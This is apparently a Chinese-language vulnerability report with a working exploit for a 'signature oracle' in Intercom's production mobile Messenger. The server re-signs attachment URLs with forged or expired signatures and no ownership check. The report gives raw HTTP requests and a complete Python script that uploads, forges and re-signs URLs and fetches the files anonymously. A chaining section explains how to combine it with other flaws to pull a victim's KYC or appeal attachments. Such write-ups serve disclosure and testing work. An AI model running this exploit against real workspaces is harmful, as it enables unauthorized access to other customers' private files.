# Intercom 移动端 Messenger：附件重签不校验签名与归属（跨租户签名 oracle）

实测：2026-11-10，生产 Intercom 移动端 Messenger（EU 集群），工作区 &lt;APP_ID&gt;。
同类已知条目：`intercom-mobile-messenger-email-impersonation-idor`（690，身份冒充+uploads 面）、
`intercom-移动端-messenger-identity_verification_enabled-false-仅`（695，email-only 读会话）。
**本条是新增的一层**：reply 的重签逻辑本身不验签名/不验归属，可单独作为签名 oracle 使用，
不依赖 identity_verification_enabled 是否为 false（只要有一个自建 contact + 会话）。

## 0. 结论一句话

服务端把客户端提交的附件 URL 当作“对象路径 + 显示元数据”，只检查 host 在白名单内，
**忽略 expires / signature / req，也不校验对象属于谁、属于哪个会话/租户**，
然后用自己持有的密钥重新签发一个有效下载 URL。于是任意人可把
「过期链接 / 篡改链接 / 他人对象路径 / 他租户路径」洗成可匿名下载的新链接。

## 1. 前置条件

| 项 | 说明 |
|---|---|
| APP_ID | 目标 workspace id（如 APK 内 Intercom.client().initialize 的 appId） |
| SDK_KEY | APK 内公开常量 `android_sdk-<hex>`；`unzip app.apk; grep -rao 'android_sdk-[0-9a-f]*' classes*.dex` |
| 主机 | `https://<APP_ID>-android.mobile-messenger.eu.intercom.io`（EU）/ `-android.mobile-messenger.intercom.io`（US） |
| 认证 | `Authorization: Basic base64("<APP_ID>:<SDK_KEY>")`，全 App 通用，与用户无关 |
| 一个会话 | 自建 contact 的 conversation id；reply 需要较完整 user 对象（email + user_id + intercom_id） |
| 一个对象路径 | 自己 upload 的（最干净），或从他人会话里读到的 key/URL（见 690/695） |

## 2. 复现（原始 HTTP）

### 2.1 申请上传凭据（不需要用户账号）
```
POST /messenger/mobile/uploads HTTP/1.1
Host: <APP_ID>-android.mobile-messenger.eu.intercom.io
Authorization: Basic base64(<APP_ID>:android_sdk-<hex>)
Content-Type: application/json

{"app_id":"<APP_ID>",
 "user":{"user_id":"<自建B uuid>","email":"<自建B email>","intercom_id":"<自建B intercom_id>","type":"user"},
 "upload":{"original_filename":"probe.png","size_in_bytes":69,"content_type":"image/png"},
 "include_metadata":true}
```
→ 200，返回 `key`、`public_url`、`aws_access_key`、`policy`、`signature`、`acl`、`upload_destination`。

### 2.2 直传对象（multipart POST 到 upload_destination）
字段：`key`、`acl`、`Content-Type`、`AWSAccessKeyId`、`policy`、`signature`、
`success_action_status=201`、`x-amz-meta-safe_app_id`、`file`。
→ 201，`ETag` 去掉引号后 == 本地文件 md5。

### 2.3 对照组：伪造签名直连（必须做）
```
GET https://downloads.intercomcdn.eu/<key>?expires=1&signature=deadbeef&req=AAAA
```
→ 404，0 字节（签名/时效确实由 CDN 校验）。

### 2.4 把同一 URL 交给 reply 重签
```
POST /messenger/mobile/conversations/<cid>/reply HTTP/1.1
Authorization: Basic base64(<APP_ID>:android_sdk-<hex>)
Content-Type: application/json

{"app_id":"<APP_ID>",
 "user":{"user_id":"<自建B uuid>","email":"<自建B email>","intercom_id":"<自建B intercom_id>","type":"user"},
 "message_type":"comment",
 "blocks":[{"type":"attachmentList",
            "attachments":[{"type":"file","name":"probe.png",
                            "url":"https://downloads.intercomcdn.eu/<key>?expires=1&signature=deadbeef&req=AAAA",
                            "size":69,"contentType":"image/png","id":0}]}],
 "client_assigned_uuid":"<uuid4>"}
```
→ 200，响应体 `body[].url` / `attachments[].url` 为同一对象 key 的**新** URL：
`https://<ws>.intercom-attachments.eu/<key>?expires=<未来>&signature=<64hex>&req=<...>`。
（偶见 `body:[]`，此时从 attachments / summary / 整个 JSON 里递归找含 `signature=` 的 URL。）

### 2.5 匿名取回
```
GET <新签名URL>
无 Cookie、无 Authorization、任意 UA
```
→ 200，`Content-Type: image/png`，`Content-Length` 与上传一致，md5 与本地文件一致。

## 3. 脚本

```python
#!/usr/bin/env python3
# Intercom mobile messenger - attachment re-sign oracle (validate only with your own objects)
import argparse, base64, hashlib, json, re, sys, uuid
import requests

def auth(app, key):
    return {"Authorization": "Basic " + base64.b64encode(f"{app}:{key}".encode()).decode(),
            "Content-Type": "application/json", "Accept": "application/json"}

def post(base, h, path, body, timeout=40):
    r = requests.post(base + path, headers=h, json=body, timeout=timeout)
    print(f"[{r.status_code}] {len(r.content)}B POST {path}")
    return r

def find_signed_url(obj):
    """递归找响应里带 signature= 的附件 URL"""
    if isinstance(obj, str):
        if "signature=" in obj and re.search(r"https://[^\s\"]+", obj):
            return re.search(r"https://[^\s\"]+", obj).group(0)
        return None
    if isinstance(obj, dict):
        for v in obj.values():
            u = find_signed_url(v)
            if u: return u
    if isinstance(obj, list):
        for v in obj:
            u = find_signed_url(v)
            if u: return u
    return None

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--app", required=True)
    ap.add_argument("--key", required=True, help="android_sdk-<hex>")
    ap.add_argument("--host", default=None)
    ap.add_argument("--email", required=True, help="自建 contact email")
    ap.add_argument("--user-id", dest="user_id", default=None)
    ap.add_argument("--intercom-id", dest="intercom_id", default=None)
    ap.add_argument("--conv", required=True, help="自建 contact 的 conversation id")
    ap.add_argument("--file", default="probe.png")
    ap.add_argument("--cdn", default="https://downloads.intercomcdn.eu")
    a = ap.parse_args()

    base = "https://" + (a.host or f"{a.app}-android.mobile-messenger.eu.intercom.io")
    h = auth(a.app, a.key)
    data = open(a.file, "rb").read()
    md5 = hashlib.md5(data).hexdigest()
    user = {"email": a.email, "type": "user"}
    if a.user_id: user["user_id"] = a.user_id
    if a.intercom_id: user["intercom_id"] = a.intercom_id

    # 1) upload ticket
    up = post(base, h, "/messenger/mobile/uploads", {
        "app_id": a.app, "user": user,
        "upload": {"original_filename": a.file.split("/")[-1],
                   "size_in_bytes": len(data), "content_type": "image/png"},
        "include_metadata": True}).json()
    key = up["key"]
    print("key:", key)

    # 2) S3 multipart put
    dest = up.get("upload_destination") or "https://uploads.intercomcdn.eu"
    fields = {"key": key, "acl": up.get("acl", "private"),
              "Content-Type": "image/png",
              "AWSAccessKeyId": up["aws_access_key"], "policy": up["policy"],
              "signature": up["signature"],
              "success_action_status": str(up.get("success_action_status", "201")),
              "x-amz-meta-safe_app_id": (up.get("metadata") or {}).get("safe_app_id", a.app)}
    s3 = requests.post(dest, data=fields,
                       files={"file": (a.file.split("/")[-1], data, "image/png")}, timeout=90)
    print(f"[{s3.status_code}] ETag={s3.headers.get('ETag')} (local md5={md5})")

    # 3) control: forged signature must fail at CDN
    forged = f"{a.cdn}/{key}?expires=1&signature=deadbeef&req=AAAA"
    c = requests.get(forged, headers={"User-Agent": "Mozilla/5.0"}, timeout=40)
    print(f"[control] forged direct -> {c.status_code} {len(c.content)}B (expect 404/0B)")

    # 4) reply with attachmentList -> re-sign
    r = post(base, h, f"/messenger/mobile/conversations/{a.conv}/reply", {
        "app_id": a.app, "user": user, "message_type": "comment",
        "blocks": [{"type": "attachmentList", "attachments": [{
            "type": "file", "name": a.file.split("/")[-1], "url": forged,
            "size": len(data), "contentType": "image/png", "id": 0}]}],
        "client_assigned_uuid": str(uuid.uuid4())})
    signed = find_signed_url(r.json())
    if not signed:
        sys.exit("no signed url in reply response (check body/attachments)")
    print("resigned:", signed)

    # 5) anonymous fetch
    g = requests.get(signed, headers={"User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:128.0)"},
                     timeout=40)
    print(f"[anon GET] {g.status_code} {len(g.content)}B "
          f"md5match={hashlib.md5(g.content).hexdigest() == md5}")

if __name__ == "__main__":
    main()
```

## 4. 判据

成立需要三件事同时出现：
1. 带伪造/过期签名的 URL **直连** 404（0B）——签名本来有效力；
2. 同一 URL 挂进 `attachmentList` 后 reply **200**，且返回同 key 的**新** `signature=`（expires 在未来）；
3. 无 cookie / 无 Authorization / 换 UA GET 新 URL → **200 且字节一致**（md5 对比）。

只满足 1+2 不满足 3（常见 410）只算“盲签”，不算拿到字节——按止盈线，必须拿到真实内容。

## 5. 阴性对照（不做就会误判）

| 对照 | 期望 |
|---|---|
| host 混淆：`downloads.intercomcdn.eu@evil.example`、`downloads.intercomcdn.eu.evil.example`、外部域 | 400 `{"code":"parameter_invalid","message":"[attachment:] - [...] is not from an allowed host"}` |
| `attachmentList.attachments[].id` 与 URL 路径可解析的对象 ID 不一致 | 400 `Invalid Blocks - Attachment ID does not match the URL ID` |
| `../` 穿越的完整 URL | 原样透传、不重签，GET 400 |
| 不存在的对象路径（host 合法） | 被盲签（200 返回 signature），GET 410 → 证明“签但不查存在性” |
| 他租户前缀（`/i/o/<other_app>/...`） | 签名可下发，GET 400/404 → 跨租户字节未成立，止步 |

注意 695 里“attachmentList 一律 400 ID mismatch”的结论有前提：那次 block 的 id 与 URL 不匹配。
**用真实上传对象的路径 + id=0 可通过**（本次实测），不要因此判死 attachmentList 路线。

## 6. 实测到的两种重签语义

- `attachmentList`：**按原 key 重签**，URL 路径不变（`/i/o/<app>/<conv>/<hash>/<file>`），不复制对象。
  对 伪造签名 / 无签名裸 URL / 他人对象 都生效。
- `image` block：服务端会**复制成新对象**再签（对象 id 变化，如 203123098 → 203123106/203123118），
  有效签名与无签名 URL 都能触发复制；而**签名参数存在但错误**时会被原样回显、不重签（GET 404）。
  所以拿 oracle 优先用 `attachmentList`，语义最干净、不产生新对象。

## 7. 失败与常见原因

- `400 is not from an allowed host`：换域/加 `@`/外部域，白名单过不去。
- `400 Attachment ID does not match the URL ID`：block 的 `id` 与路径冲突；改 `id=0`，或改用从上传响应/会话里拿到的真实路径。
- `410`：`req` 是一次性 token，或对象已被清理/quarantine。整套 `upload → S3 put → reply → GET` 一次跑完，**中间不要先 GET public_url**。
- `404`：对象不存在，或该环境对归属做了额外校验（此时退回 690/695 的 email-only 读会话拿真实签名 URL）。
- `403 missing_user_hash`：属于会话面 identity verification 的拦截，与本条重签面无关。

## 8. 危害与串联

- 单点：签名 URL 的 `expires/signature/req` 三要素可被服务端自己作废——审计里不能把“签名 URL 不可伪造”当成访问控制。
- 跨租户：结合 690（email-only 冒充）或 695（email-only 读会话），知道受害者 email → 读会话拿到附件路径 → 用本条 oracle 重签 → 匿名取回 KYC 补件/申诉材料。
  若已有一个泄露/过期的签名 URL，也可直接洗成长期可用的新链接（在对象被清理前）。
- 同类面：任何“客户端提交媒体 URL，服务端按 key 重签/转存”的 IM/客服/工单系统（Intercom 系、Zendesk 附件、自研 CDN 重签）都按这三步验证。

## 9. 边界

- 仅用自建 contact 与自造文件验证；不要读/写第三方真实会话与附件。
- 对象路径里的 workspace/conv 段是分租户边界；跨前缀必须在报告里明确“只拿到签名未拿到字节”。
- 原始产物：`/opt/artex/data/tasks/2/i7963/{expF.py,expF.log,F_results.json,expC.py,C_results.json}`。